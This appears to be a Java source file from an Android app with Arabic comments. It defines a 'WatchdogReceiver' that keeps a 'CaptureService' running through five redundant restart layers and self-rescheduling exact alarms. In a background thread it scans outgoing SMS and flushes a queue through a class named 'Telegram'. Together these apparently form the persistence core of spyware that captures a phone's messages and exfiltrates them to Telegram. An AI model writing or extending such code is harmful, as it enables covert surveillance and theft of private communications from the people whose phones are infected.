package com.hakim.eila;

import android.app.AlarmManager;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.SystemClock;

/**
 * WatchdogReceiver — حماية متعددة الطبقات.
 *
 * ✅ V2.0 — التحسينات:
 *  - 🆕 5 طبقات حماية
 *  - 🆕 retry فوري بعد 30 ثانية
 *  - 🆕 Self-healing (فحص الخدمة + الطابور)
 *  - 🆕 Alarm احتياطي بعد 5 دقائق
 *  - 🆕 كشف إذا كانت الخدمة متوقفة وإعادة تشغيلها
 *  - كل الوظائف السابقة محفوظة
 */
public class WatchdogReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(final Context context, Intent intent) {
        try {
            final Context app = context.getApplicationContext();

            /* ══════════════════════════════════════════════
             * الطبقة 1: تشغيل الخدمة فوراً
             * ══════════════════════════════════════════════ */
            try { CaptureService.start(app); } catch (Exception ignored) {}

            /* ══════════════════════════════════════════════
             * الطبقة 2: إعادة جدولة Alarm الرئيسي
             * ══════════════════════════════════════════════ */
            try { CaptureService.arm(app); } catch (Exception ignored) {}

            /* ══════════════════════════════════════════════
             * الطبقة 3: retry سريع بعد 30 ثانية
             * ══════════════════════════════════════════════ */
            try { CaptureService.retry(app, 30000L); } catch (Exception ignored) {}

            /* ══════════════════════════════════════════════
             * الطبقة 4: مهام خلفية + Self-healing
             * ══════════════════════════════════════════════ */
            new Thread(new Runnable() {
					public void run() {
						try {
							SmsOutboxObserver.scan(app);
							Telegram.flush(app);

							/* ✅ Self-healing */
							try {
								Store st = new Store(app);
								if (st.ready()) {
									/* فحص الطابور */
									int q = Telegram.queuedCount(app);
									if (q > 100) {
										Telegram.journal(app, "🔧 Watchdog: الطابور ممتلئ ("
														 + q + ") — تنظيف");
										Telegram.cleanupFiles(app);
									}

									/* فحص الخدمة */
									if (!isServiceRunning(app)) {
										Telegram.journal(app, "🔧 Watchdog: الخدمة متوقفة — إعادة");
										CaptureService.start(app);
									}
								}
							} catch (Exception ignored) {}

						} catch (Exception ignored) {}
					}
				}, "watchdog").start();

            /* ══════════════════════════════════════════════
             * الطبقة 5: Alarm احتياطي بعد 5 دقائق
             * ══════════════════════════════════════════════ */
            scheduleBackupAlarm(app);

        } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * isServiceRunning — فحص حالة الخدمة
     * ══════════════════════════════════════════════ */

    private boolean isServiceRunning(Context c) {
        try {
            android.app.ActivityManager am = (android.app.ActivityManager)
                c.getSystemService(Context.ACTIVITY_SERVICE);
            if (am == null) return false;

            java.util.List<android.app.ActivityManager.RunningServiceInfo> services =
                am.getRunningServices(50);
            if (services == null) return false;

            for (android.app.ActivityManager.RunningServiceInfo s : services) {
                if (s.service.getClassName().equals(CaptureService.class.getName())) {
                    return true;
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    /* ══════════════════════════════════════════════
     * scheduleBackupAlarm — Alarm احتياطي
     * ══════════════════════════════════════════════ */

    private void scheduleBackupAlarm(Context app) {
        try {
            AlarmManager am = (AlarmManager) app.getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;

            PendingIntent pi = PendingIntent.getBroadcast(app, 1003,
														  new Intent(app, WatchdogReceiver.class),
														  PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);

            if (Build.VERSION.SDK_INT >= 23) {
                am.setExactAndAllowWhileIdle(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    SystemClock.elapsedRealtime() + 5 * 60_000L, pi);
            } else {
                am.set(AlarmManager.ELAPSED_REALTIME_WAKEUP,
					   SystemClock.elapsedRealtime() + 5 * 60_000L, pi);
            }
        } catch (Exception ignored) {}
    }
}
